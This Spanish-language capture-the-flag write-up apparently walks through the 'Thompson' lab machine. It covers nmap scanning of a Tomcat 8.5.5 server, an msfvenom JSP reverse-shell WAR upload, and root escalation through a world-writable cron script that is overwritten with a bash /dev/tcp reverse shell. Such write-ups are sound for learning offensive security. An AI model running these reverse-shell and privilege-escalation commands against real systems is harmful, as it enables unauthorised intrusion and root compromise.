### 1. Escaneo de puertos

La evaluación comenzó con un escaneo de puertos, el cual identificó dos puertos abiertos en el objetivo.

```
scapot --target $TARGET -m top --banner --threads 5000
```

<img src="/budahacksecurity/uploads/md_images/thompson/thomp.png" style="max-width:100%; border-radius:8px;">

A continuación, utilizamos los scripts NSE (Nmap Scripting Engine) de Nmap para realizar un análisis más profundo del objetivo.

```
sudo nmap -p22,8080 -sSVC --min-rate 5000 -T5 -Pn -n -vvv $TARGET
```

```
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
8080/tcp open  http    syn-ack ttl 62 Apache Tomcat 8.5.5
| http-methods:
|_  Supported Methods: GET HEAD POST
|_http-favicon: Apache Tomcat
|_http-title: Apache Tomcat/8.5.5
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Encontramos un servidor **Apache Tomcat 8.5.5** en el puerto 8080.

### 2. Explotación

Encontramos credenciales de Tomcat en el archivo que devuelve el error `401 Unauthorized`.

<img src="/budahacksecurity/uploads/md_images/thompson/thomp2.png" style="max-width:100%; border-radius:8px;">

Después de obtener acceso de administrador al panel de Tomcat, subimos un archivo `.war` con una reverse shell generada con `msfvenom` para obtener ejecución remota de código.

```
sudo msfvenom -p java/jsp_shell_reverse_tcp LHOST=<IP> LPORT=4444 -f war -o upload.war
```

<img src="/budahacksecurity/uploads/md_images/thompson/thomp3.png" style="max-width:100%; border-radius:8px;">

### 3. Post-explotación

Enumeramos el objetivo y descubrimos al usuario `jack`, junto con la bandera `user.txt`.

```
cat /etc/passwd | grep "/bin/bash" | cut -d':' -f1
root
jack
tomcat
```

Después de obtener la bandera `user.txt`, continuamos con la enumeración del objetivo y descubrimos un script de Bash llamado `id.sh` en el directorio personal del usuario `jack`.

```
#!/bin/bash
id > test.txt
```

El script simplemente ejecuta el comando `id` y guarda su salida en el archivo `test.txt`.

A continuación, revisamos las tareas programadas del sistema (`cron`) y encontramos la siguiente entrada:

```
* * * * * root cd /home/jack && bash id.sh
```

Esta tarea programada indica que cada minuto el usuario `root` cambia al directorio `/home/jack` y ejecuta el script `id.sh` utilizando Bash.

Al inspeccionar los permisos del script, observamos que está configurado con permisos `777`, lo que significa que cualquier usuario del sistema puede leer, escribir y ejecutarlo. Debido a que el script es ejecutado periódicamente por `root`, un atacante puede modificar su contenido para que, cuando la tarea `cron` se ejecute, los comandos maliciosos se ejecuten con privilegios de `root`. Esta configuración insegura permite realizar una escalada de privilegios, por ejemplo, obteniendo una shell como `root` o accediendo a la bandera `root.txt`.

### 4. Escalada de privilegios a root

Sobrescribimos el contenido de `id.sh` con una reverse shell. Cuando la tarea `cron` de `root` lo ejecute (cada minuto), recibiremos una shell con privilegios de `root`.

```
echo "bash -c 'exec bash -i &>/dev/tcp/192.168.159.19/9001 <&1'" > id.sh
```

<img src="/budahacksecurity/uploads/md_images/thompson/thomp4.png" style="max-width:100%; border-radius:8px;">

Tras esperar a la siguiente ejecución del `cron`, recibimos la conexión como `root` y pudimos leer la bandera `root.txt`, completando la máquina Thompson.
